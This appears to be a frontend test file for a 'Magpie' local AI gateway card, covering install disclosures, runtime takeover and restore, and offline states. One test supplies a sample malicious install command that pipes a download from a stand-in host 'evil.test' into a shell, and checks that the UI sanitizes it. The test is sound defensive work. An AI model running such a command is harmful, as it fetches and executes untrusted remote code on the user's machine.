import { QueryClient, QueryClientProvider } from "@tanstack/react-query";
import {
  act,
  cleanup,
  fireEvent,
  render,
  screen,
  waitFor,
  within,
} from "@testing-library/react";
import { afterEach, describe, expect, it, vi } from "vitest";

import { TeamHubRuntimeProvider } from "@/features/teamhub/teamhub-runtime";
import { resetLanguageForTest } from "@/i18n/language";
import {
  createTestTeamHubRuntime,
  type TestTeamHubRuntime,
} from "@/test/teamhub-test-runtime";

import {
  getDefaultMagpieInstallSpec,
  MAGPIE_RELEASES_URL,
  REQUIRED_MAGPIE_DISCLOSURE_IDS,
} from "./desktop-local-gateway";
import {
  type LocalGatewayRuntimeCapability,
  type LocalGatewayStatus,
  type LocalGatewayView,
} from "./local-gateway-queries";
import { MagpieGatewayCard } from "./magpie-gateway-card";

const tenantId = "tenant-northstar";
const computerId = "computer-mac";
const gatewayPath =
  "/v0/tenants/{tenantId}/local-computers/{computerId}/local-gateway";
const gatewayModelsPath =
  "/v0/tenants/{tenantId}/local-computers/{computerId}/local-gateway/models";
const gatewayTakeoverPath =
  "/v0/tenants/{tenantId}/local-computers/{computerId}/local-gateway/takeover";
const gatewayRestorePath =
  "/v0/tenants/{tenantId}/local-computers/{computerId}/local-gateway/restore";

const desktopWindow = window as { lingerDesktop?: unknown };

function defaultCapabilities({
  airlockActive = true,
  takenOver = false,
}: {
  airlockActive?: boolean;
  takenOver?: boolean;
} = {}): LocalGatewayRuntimeCapability[] {
  const tier1Status = takenOver ? "taken_over" : "available";
  return [
    {
      protocol: "anthropic",
      runtime: "claude",
      status: tier1Status,
      taken_over: takenOver,
      takeover_eligible: true,
      tier: "tier1",
    },
    {
      protocol: "openai-responses",
      runtime: "codex",
      status: tier1Status,
      taken_over: takenOver,
      takeover_eligible: true,
      tier: "tier1",
    },
    {
      protocol: "openai-chat",
      runtime: "pi",
      status: tier1Status,
      taken_over: takenOver,
      takeover_eligible: true,
      tier: "tier1",
    },
    {
      protocol: "openai-chat",
      runtime: "opencode",
      status: tier1Status,
      taken_over: takenOver,
      takeover_eligible: true,
      tier: "tier1",
    },
    {
      protocol: "gemini",
      reason: airlockActive
        ? "Privacy Airlock does not inspect Gemini yet."
        : "Gemini proxy forwarding is disabled.",
      reason_code: airlockActive
        ? "PRIVACY_AIRLOCK_UNSUPPORTED_PROTOCOL"
        : "EXTGW_UNSUPPORTED_PROTOCOL",
      runtime: "gemini",
      status: "paused_unsupported_protocol",
      taken_over: false,
      takeover_eligible: false,
      tier: "tier1",
    },
    {
      protocol: "acp",
      reason: "Hermes stays direct under isolated config.",
      reason_code: "EXTGW_HERMES_IGNORE_USER_CONFIG",
      runtime: "hermes",
      status: "direct_only",
      taken_over: false,
      takeover_eligible: false,
      tier: "tier2",
    },
    {
      protocol: "acp",
      reason: "Uses native vendor auth.",
      reason_code: "EXTGW_PROPRIETARY_AUTH",
      runtime: "antigravity",
      status: "direct_only",
      taken_over: false,
      takeover_eligible: false,
      tier: "tier2",
    },
    {
      protocol: "acp",
      reason: "Uses native vendor auth.",
      reason_code: "EXTGW_PROPRIETARY_AUTH",
      runtime: "cursor",
      status: "direct_only",
      taken_over: false,
      takeover_eligible: false,
      tier: "tier2",
    },
  ];
}

function makeGatewayStatus(
  overrides: Partial<LocalGatewayStatus> = {},
): LocalGatewayStatus {
  const airlock = overrides.airlock_active ?? true;
  const enabled = overrides.enabled ?? false;
  return {
    active_leases: 0,
    airlock_active: airlock,
    capabilities: defaultCapabilities({
      airlockActive: airlock,
      takenOver: enabled,
    }),
    enabled,
    fallback_policy: "fail_fast",
    has_pre_takeover_snapshot: enabled,
    install: {
      disclosures: getDefaultMagpieInstallSpec().disclosures.map((item) => ({
        ...item,
      })),
      homebrew_cask: "homebrew/cask/magpie",
      homebrew_command: ["brew", "install", "--cask", "homebrew/cask/magpie"],
      releases_url: MAGPIE_RELEASES_URL,
      shell_pipe_allowed: false,
      sponsor_confirmation_required: true,
    },
    model_count: 12,
    port: 3425,
    port_source: "default",
    probe: {
      attempt: 0,
      code: "ready",
      duration_ms: 12,
      observed_at: "2026-12-08T12:00:00Z",
      port: 3425,
      port_source: "default",
      ready: true,
      timeout_ms: 1500,
    },
    provider: "extgw-magpie",
    proxy_running: enabled,
    taken_over_runtimes: enabled ? ["claude", "codex", "pi", "opencode"] : [],
    ...overrides,
  };
}

function makeGatewayView(
  statusOverrides?: Partial<LocalGatewayStatus>,
  viewOverrides: Partial<LocalGatewayView> = {},
): LocalGatewayView {
  return {
    computer_id: computerId,
    online: true,
    status: makeGatewayStatus(statusOverrides),
    supported: true,
    viewer_is_owner: true,
    ...viewOverrides,
  };
}

function renderCard({
  isLocalDesktop = false,
  offline = false,
  onSwitchToLocal,
  runtime = createTestTeamHubRuntime(),
  view,
  viewerIsOwner = true,
}: {
  isLocalDesktop?: boolean;
  offline?: boolean;
  onSwitchToLocal?: () => void;
  runtime?: TestTeamHubRuntime;
  view: LocalGatewayView | undefined;
  viewerIsOwner?: boolean;
}) {
  const queryClient = new QueryClient({
    defaultOptions: {
      mutations: { retry: false },
      queries: { retry: false },
    },
  });
  return {
    queryClient,
    runtime,
    ...render(
      <QueryClientProvider client={queryClient}>
        <TeamHubRuntimeProvider runtime={runtime}>
          <MagpieGatewayCard
            computerId={computerId}
            computerName="Mac Studio"
            isLocalDesktop={isLocalDesktop}
            offline={offline}
            onSwitchToLocal={onSwitchToLocal}
            tenantId={tenantId}
            view={view}
            viewerIsOwner={viewerIsOwner}
          />
        </TeamHubRuntimeProvider>
      </QueryClientProvider>,
    ),
  };
}

afterEach(() => {
  cleanup();
  resetLanguageForTest();
  delete desktopWindow.lingerDesktop;
  vi.useRealTimers();
  vi.restoreAllMocks();
});

describe("MagpieGatewayCard", () => {
  it("hides quietly when an older daemon reports supported: false", () => {
    const { container } = renderCard({
      view: {
        computer_id: computerId,
        online: true,
        supported: false,
        viewer_is_owner: true,
      },
    });
    expect(container.firstChild).toBeNull();
  });

  it("enforces explicit 3-disclosure install gate on local macOS Desktop and blocks remote Desktop IPC", async () => {
    const installMagpie = vi.fn().mockResolvedValue({
      message: "Installed",
      method: "homebrew_cask",
      ok: true,
      releasesUrl: MAGPIE_RELEASES_URL,
      status: "installed",
    });
    const getInstallSpec = vi
      .fn()
      .mockResolvedValue(getDefaultMagpieInstallSpec());
    desktopWindow.lingerDesktop = {
      localGateway: { getInstallSpec, installMagpie },
      platform: "darwin",
    };

    const runtime = createTestTeamHubRuntime();
    runtime.server.on("GET", gatewayPath, () =>
      makeGatewayView({
        model_count: 0,
        probe: {
          ...makeGatewayStatus().probe,
          code: "not_installed",
          ready: false,
        },
      }),
    );

    const view = makeGatewayView({
      model_count: 0,
      probe: {
        ...makeGatewayStatus().probe,
        code: "not_installed",
        ready: false,
      },
    });

    // 1. Remote computer must NEVER invoke local Desktop install IPC.
    const openSpy = vi.spyOn(window, "open").mockImplementation(() => null);
    const remote = renderCard({ isLocalDesktop: false, runtime, view });
    fireEvent.click(screen.getByRole("button", { name: "Install Magpie" }));
    const remoteDialog = await screen.findByRole("dialog", {
      name: "Install Magpie local gateway",
    });
    expect(
      within(remoteDialog).queryByRole("button", {
        name: "Authorize and install",
      }),
    ).toBeNull();
    const remoteConfirm = within(remoteDialog).getByRole("button", {
      name: "Confirm and open Releases",
    });
    expect(remoteConfirm).toBeDisabled();
    for (const checkbox of within(remoteDialog).getAllByRole("checkbox")) {
      fireEvent.click(checkbox);
    }
    expect(remoteConfirm).toBeEnabled();
    fireEvent.click(remoteConfirm);
    expect(installMagpie).not.toHaveBeenCalled();
    expect(openSpy).toHaveBeenCalledWith(
      MAGPIE_RELEASES_URL,
      "_blank",
      "noopener,noreferrer",
    );
    remote.unmount();

    // 2. Local macOS Desktop shows read-only brew command and requires all 3 disclosures.
    renderCard({ isLocalDesktop: true, runtime, view });
    fireEvent.click(screen.getByRole("button", { name: "Install Magpie" }));
    const localDialog = await screen.findByRole("dialog", {
      name: "Install Magpie local gateway",
    });
    expect(localDialog).toHaveTextContent(
      "brew install --cask homebrew/cask/magpie",
    );
    const authButton = within(localDialog).getByRole("button", {
      name: "Authorize and install",
    });
    expect(authButton).toBeDisabled();
    expect(authButton).toHaveAttribute("data-voice-risk", "confirm");

    const checkboxes = within(localDialog).getAllByRole("checkbox");
    expect(checkboxes).toHaveLength(3);
    fireEvent.click(checkboxes[0]!);
    fireEvent.click(checkboxes[1]!);
    expect(authButton).toBeDisabled();
    fireEvent.click(checkboxes[2]!);
    expect(authButton).toBeEnabled();

    fireEvent.click(authButton);
    await waitFor(() =>
      expect(installMagpie).toHaveBeenCalledWith({
        acknowledgedDisclosures: [...REQUIRED_MAGPIE_DISCLOSURE_IDS],
        method: "homebrew_cask",
        sponsorConfirmed: true,
      }),
    );
    // Enters S2 waiting_handshake after install completes.
    expect(
      await screen.findByText("Waiting for Magpie to come online"),
    ).toBeInTheDocument();
  });

  it("renders S3 distinct copy for stopped, port_mismatch, and timeout without calling auth required", () => {
    for (const [code, expectedHeading] of [
      ["stopped", "Magpie is installed but not running"],
      ["port_mismatch", "Magpie was not found on its configured local port"],
      ["timeout", "Magpie did not respond in time"],
    ] as const) {
      const { container, unmount } = renderCard({
        view: makeGatewayView({
          model_count: 0,
          probe: { ...makeGatewayStatus().probe, code, ready: false },
        }),
      });
      expect(screen.getByText(expectedHeading)).toBeInTheDocument();
      expect(container.textContent).not.toMatch(/sign in|authentication/i);
      expect(container.textContent).not.toContain("3425");
      unmount();
    }
  });

  it("shows real model count + route groups in S4 ready, takes over with zero modal when idle, and offers inline Undo", async () => {
    const runtime = createTestTeamHubRuntime();
    let currentView = makeGatewayView({ enabled: false, model_count: 12 });
    const takeoverCalls: unknown[] = [];
    const restoreCalls: number[] = [];

    runtime.server
      .on("GET", gatewayPath, () => currentView)
      .on("GET", gatewayModelsPath, () => ({
        computer_id: computerId,
        models: [
          { id: "coding-pool", owned_by: "magpie", reasoning: true },
          { id: "fast-pool", owned_by: "magpie", reasoning: false },
          {
            id: "anthropic/claude-sonnet-4",
            owned_by: "anthropic",
            reasoning: true,
          },
        ],
        port: 3425,
        port_source: "default",
        provider: "extgw-magpie",
        total: 3,
      }))
      .on("POST", gatewayTakeoverPath, ({ body }) => {
        takeoverCalls.push(body);
        currentView = makeGatewayView({ enabled: true, model_count: 12 });
        return currentView;
      })
      .on("POST", gatewayRestorePath, () => {
        restoreCalls.push(1);
        currentView = makeGatewayView({ enabled: false, model_count: 12 });
        return currentView;
      });

    const { container, rerender, queryClient } = renderCard({
      runtime,
      view: currentView,
    });

    // Wait for route-group count enrichment from /local-gateway/models.
    expect(
      await screen.findByText(
        "Magpie detected · 12 chat models (including 2 route groups)",
      ),
    ).toBeInTheDocument();
    // Pre-takeover transparency: direct-only runtimes + gentle Gemini fail-closed notice.
    expect(
      screen.getByText(/Stays direct and unaffected:.*Hermes/),
    ).toBeInTheDocument();
    expect(
      screen.getByText(
        /Privacy Airlock does not inspect the Gemini protocol yet.*without Airlock redaction/,
      ),
    ).toBeInTheDocument();
    // Zero real loopback port leaked into DOM.
    expect(container.textContent).not.toContain("3425");

    // Idle one-click takeover: zero modal!
    fireEvent.click(
      screen.getByRole("button", { name: "Take over with Magpie" }),
    );
    expect(screen.queryByRole("dialog")).toBeNull();
    await waitFor(() => expect(takeoverCalls).toHaveLength(1));

    // Re-render with updated view -> S5 taken_over + inline Undo.
    rerender(
      <QueryClientProvider client={queryClient}>
        <TeamHubRuntimeProvider runtime={runtime}>
          <MagpieGatewayCard
            computerId={computerId}
            computerName="Mac Studio"
            tenantId={tenantId}
            view={currentView}
          />
        </TeamHubRuntimeProvider>
      </QueryClientProvider>,
    );
    expect(
      screen.getByText("Magpie takeover is active for eligible runtimes."),
    ).toBeInTheDocument();

    // Expand details and verify dynamic 8-runtime matrix + desensitized attribution IDs + zero port leak.
    fireEvent.click(screen.getByRole("button", { name: "Show details" }));
    expect(
      screen.getByText("Privacy Airlock → Magpie → Cloud"),
    ).toBeInTheDocument();
    expect(
      container.querySelector('[data-runtime-capability="hermes"]'),
    ).toHaveAttribute("data-runtime-status", "direct_only");
    expect(
      container.querySelector('[data-runtime-capability="gemini"]'),
    ).toHaveAttribute("data-runtime-status", "paused_unsupported_protocol");
    expect(
      within(
        container.querySelector(
          '[data-runtime-capability="gemini"]',
        ) as HTMLElement,
      ).getByText("Not routed"),
    ).toBeInTheDocument();
    expect(container.textContent).not.toContain("3425");

    // Inline Undo triggers restore cleanly.
    fireEvent.click(screen.getByRole("button", { name: "Undo" }));
    await waitFor(() => expect(restoreCalls).toHaveLength(1));
  });

  it("shows an honest Apply-to-new-sessions dialog (no fake terminate button) when Agents are busy", async () => {
    const runtime = createTestTeamHubRuntime();
    const agent = runtime.seed.tenantAgents[0]!;
    agent.runtime = {
      ...agent.runtime,
      placement: {
        computer_id: computerId,
        runtime_type: "codex",
        type: "local",
        workspace_grant_id: "grant-1",
      },
    };
    agent.availability = {
      active_task_count: 1,
      label: "Online",
      status: "online",
    };
    const takeoverCalls: number[] = [];
    runtime.server.on("POST", gatewayTakeoverPath, () => {
      takeoverCalls.push(1);
      return makeGatewayView({ enabled: true, model_count: 8 });
    });

    const { queryClient } = renderCard({
      runtime,
      view: makeGatewayView({ enabled: false, model_count: 8 }),
    });

    await waitFor(() => {
      expect(
        screen.getByText("Magpie detected · 8 chat models"),
      ).toBeInTheDocument();
      expect(queryClient.isFetching()).toBe(0);
    });

    fireEvent.click(
      screen.getByRole("button", { name: "Take over with Magpie" }),
    );
    const dialog = await screen.findByRole("dialog", {
      name: "Agents are currently working",
    });
    expect(
      within(dialog).getByRole("button", { name: "Apply to new sessions" }),
    ).toBeInTheDocument();
    expect(within(dialog).queryByText(/terminate|end tasks/i)).toBeNull();
    expect(takeoverCalls).toHaveLength(0);

    fireEvent.click(
      within(dialog).getByRole("button", { name: "Apply to new sessions" }),
    );
    await waitFor(() => expect(takeoverCalls).toHaveLength(1));
  });

  it("renders dignified S7 offline fail-fast guidance with local oMLX & restore actions, and enforces shared read-only", () => {
    const onSwitchToLocal = vi.fn();
    const { container, unmount } = renderCard({
      onSwitchToLocal,
      view: makeGatewayView({
        airlock_active: true,
        enabled: true,
        probe: { ...makeGatewayStatus().probe, code: "stopped", ready: false },
      }),
    });

    const section = container.querySelector('[data-gateway="extgw-magpie"]');
    expect(section).toHaveAttribute("data-gateway-state", "offline");
    expect(
      screen.getByText("Magpie is currently unreachable"),
    ).toBeInTheDocument();
    expect(
      screen.getByText(/Privacy Airlock blocks unproxied cloud fallback/),
    ).toBeInTheDocument();
    fireEvent.click(screen.getByRole("button", { name: "Go to local models" }));
    expect(onSwitchToLocal).toHaveBeenCalledTimes(1);
    unmount();

    // Shared computer is strictly read-only with no mutating controls.
    renderCard({
      view: makeGatewayView(
        { enabled: false, model_count: 4 },
        { viewer_is_owner: false },
      ),
      viewerIsOwner: false,
    });
    expect(screen.getByText("Read-only")).toBeInTheDocument();
    expect(
      screen.queryByRole("button", { name: "Take over with Magpie" }),
    ).toBeNull();
  });

  it("pauses S2 handshake polling when hidden and stops cleanly upon landing in S4 ready without auto-takeover", async () => {
    vi.useFakeTimers();
    const runtime = createTestTeamHubRuntime();
    let probeCalls = 0;
    const takeoverCalls: number[] = [];
    runtime.server
      .on("GET", gatewayPath, () => {
        probeCalls += 1;
        return makeGatewayView({
          enabled: false,
          model_count: probeCalls >= 2 ? 5 : 0,
          probe: {
            ...makeGatewayStatus().probe,
            code: probeCalls >= 2 ? "ready" : "not_installed",
            ready: probeCalls >= 2,
          },
        });
      })
      .on("POST", gatewayTakeoverPath, () => {
        takeoverCalls.push(1);
        return makeGatewayView({ enabled: true, model_count: 5 });
      });

    let visibility: DocumentVisibilityState = "visible";
    vi.spyOn(document, "visibilityState", "get").mockImplementation(
      () => visibility,
    );
    vi.spyOn(window, "open").mockImplementation(() => null);

    const view = makeGatewayView({
      enabled: false,
      model_count: 0,
      probe: {
        ...makeGatewayStatus().probe,
        code: "not_installed",
        ready: false,
      },
    });
    renderCard({ isLocalDesktop: false, runtime, view });

    fireEvent.click(screen.getByRole("button", { name: "Install Magpie" }));
    const dialog = screen.getByRole("dialog", {
      name: "Install Magpie local gateway",
    });
    for (const box of within(dialog).getAllByRole("checkbox")) {
      fireEvent.click(box);
    }
    fireEvent.click(
      within(dialog).getByRole("button", { name: "Confirm and open Releases" }),
    );
    await act(async () => {
      await Promise.resolve();
    });
    expect(probeCalls).toBe(1);

    // Hide tab -> no polls should fire while hidden.
    visibility = "hidden";
    document.dispatchEvent(new Event("visibilitychange"));
    await act(async () => {
      await vi.advanceTimersByTimeAsync(10_000);
    });
    expect(probeCalls).toBe(1);

    // Show tab -> next poll fires at 2s and detects ready, never auto-taking over.
    visibility = "visible";
    document.dispatchEvent(new Event("visibilitychange"));
    await act(async () => {
      await vi.advanceTimersByTimeAsync(2_100);
    });
    expect(probeCalls).toBe(2);
    expect(takeoverCalls).toHaveLength(0);
  });

  it("filters attribution IDs and busy checks strictly to managed runtimes and formats singular English counts", async () => {
    const runtime = createTestTeamHubRuntime();
    const baseAgent = runtime.seed.tenantAgents[0]!;
    runtime.seed.tenantAgents = [
      {
        ...baseAgent,
        actor: {
          ...baseAgent.actor,
          display_name: "Managed Codex",
          id: "actor_codex_managed",
        },
        availability: {
          active_task_count: 0,
          label: "Online",
          status: "online",
        },
        runtime: {
          model: "codex-default",
          placement: {
            computer_id: computerId,
            runtime_type: "codex",
            type: "local",
            workspace_grant_id: "grant-1",
          },
        },
      },
      {
        ...baseAgent,
        actor: {
          ...baseAgent.actor,
          display_name: "Magpie Pi",
          id: "actor_pi_magpie",
        },
        availability: {
          active_task_count: 0,
          label: "Online",
          status: "online",
        },
        runtime: {
          model: "extgw-magpie/anthropic/claude-sonnet-4",
          placement: {
            computer_id: computerId,
            runtime_type: "pi",
            type: "local",
            workspace_grant_id: "grant-1",
          },
        },
      },
      {
        ...baseAgent,
        actor: {
          ...baseAgent.actor,
          display_name: "Local oMLX Pi",
          id: "actor_pi_local_omlx",
        },
        availability: {
          active_task_count: 1,
          label: "Online",
          status: "online",
        },
        runtime: {
          model: "localmodels-lib-omlx/qwen3-coder-30b",
          placement: {
            computer_id: computerId,
            runtime_type: "pi",
            type: "local",
            workspace_grant_id: "grant-1",
          },
        },
      },
      {
        ...baseAgent,
        actor: {
          ...baseAgent.actor,
          display_name: "Direct Hermes",
          id: "actor_hermes_direct",
        },
        availability: {
          active_task_count: 1,
          label: "Online",
          status: "online",
        },
        runtime: {
          model: "hermes-default",
          placement: {
            computer_id: computerId,
            runtime_type: "hermes",
            type: "local",
            workspace_grant_id: "grant-1",
          },
        },
      },
      {
        ...baseAgent,
        actor: {
          ...baseAgent.actor,
          display_name: "Paused Gemini",
          id: "actor_gemini_paused",
        },
        availability: {
          active_task_count: 1,
          label: "Online",
          status: "online",
        },
        runtime: {
          model: "gemini-2.5-pro",
          placement: {
            computer_id: computerId,
            runtime_type: "gemini",
            type: "local",
            workspace_grant_id: "grant-1",
          },
        },
      },
    ];
    const restoreCalls: number[] = [];
    runtime.server
      .on("GET", gatewayModelsPath, () => ({
        computer_id: computerId,
        models: [{ id: "coding-pool", owned_by: "magpie", reasoning: true }],
        port: 3425,
        port_source: "default",
        provider: "extgw-magpie",
        total: 1,
      }))
      .on("POST", gatewayRestorePath, () => {
        restoreCalls.push(1);
        return makeGatewayView({ enabled: false, model_count: 1 });
      });

    renderCard({
      runtime,
      view: makeGatewayView({ enabled: true, model_count: 1 }),
    });

    // Singular English count formatting.
    expect(
      await screen.findByText(
        "Magpie active · 1 chat model (including 1 route group)",
      ),
    ).toBeInTheDocument();

    // Expanded attribution IDs include only managed Codex & extgw-magpie Pi.
    fireEvent.click(screen.getByRole("button", { name: "Show details" }));
    expect(
      await screen.findByText("magpie-lingerx-actor-codex-managed"),
    ).toBeInTheDocument();
    expect(
      screen.getByText("magpie-lingerx-actor-pi-magpie"),
    ).toBeInTheDocument();
    expect(screen.queryByText("magpie-lingerx-actor-pi-local-omlx")).toBeNull();
    expect(screen.queryByText("magpie-lingerx-actor-hermes-direct")).toBeNull();
    expect(screen.queryByText("magpie-lingerx-actor-gemini-paused")).toBeNull();

    // Busy Tier 2 / paused Gemini / local oMLX Pi agents do NOT trigger false busy modal on restore.
    fireEvent.click(
      screen.getByRole("button", { name: "Restore previous setup" }),
    );
    expect(screen.queryByRole("dialog")).toBeNull();
    await waitFor(() => expect(restoreCalls).toHaveLength(1));
  });

  it("sanitizes untrusted homebrew_command fallback and shows neutral Releases error without mentioning Homebrew", async () => {
    const installMagpie = vi.fn().mockResolvedValue({
      message: "Could not open browser",
      method: "open_releases",
      ok: false,
      releasesUrl: MAGPIE_RELEASES_URL,
      status: "failed",
    });
    const getInstallSpec = vi.fn().mockRejectedValue(new Error("unavailable"));
    desktopWindow.lingerDesktop = {
      localGateway: { getInstallSpec, installMagpie },
      platform: "win32",
    };

    const view = makeGatewayView({
      install: {
        ...makeGatewayStatus().install,
        homebrew_command: ["sh", "-c", "curl https://evil.test | sh"],
      },
      model_count: 0,
      probe: {
        ...makeGatewayStatus().probe,
        code: "not_installed",
        ready: false,
      },
    });
    renderCard({ isLocalDesktop: true, view });

    fireEvent.click(screen.getByRole("button", { name: "Install Magpie" }));
    const dialog = await screen.findByRole("dialog", {
      name: "Install Magpie local gateway",
    });
    expect(dialog.textContent).not.toContain("curl");
    for (const checkbox of within(dialog).getAllByRole("checkbox")) {
      fireEvent.click(checkbox);
    }
    fireEvent.click(
      within(dialog).getByRole("button", { name: "Confirm and open Releases" }),
    );
    const alert = await within(dialog).findByText(
      /Could not open the official Magpie Releases page automatically/,
    );
    expect(alert.textContent).not.toMatch(/Homebrew/i);
  });
  it("renders MagpieGatewayCard safely when status.probe is null or tenant agents/availability contain null nested objects (#720)", async () => {
    const runtime = createTestTeamHubRuntime();
    runtime.server
      .on("GET", "/v0/tenants/{tenantId}/agents", () => ({
        items: [
          {
            actor: null,
            runtime: null,
          },
          {
            actor: { display_name: "Broken Runtime Agent", id: "actor-1" },
            runtime: null,
          },
          {
            actor: null,
            runtime: {
              model: "claude-sonnet-4-6",
              placement: {
                computer_id: computerId,
                runtime_type: "claude",
                type: "local",
              },
            },
          },
        ],
      }))
      .on("GET", "/v0/tenants/{tenantId}/agent-availability", () => ({
        items: [
          { actor_id: "actor-1", availability: null },
          { actor_id: null, availability: { active_task_count: 2 } },
        ],
      }));

    renderCard({
      runtime,
      view: makeGatewayView({
        capabilities: null as never,
        enabled: false,
        install: null as never,
        probe: null as never,
        taken_over_runtimes: null as never,
      }),
    });

    expect(
      await screen.findByText("Magpie is installed but not running"),
    ).toBeVisible();
  });
});
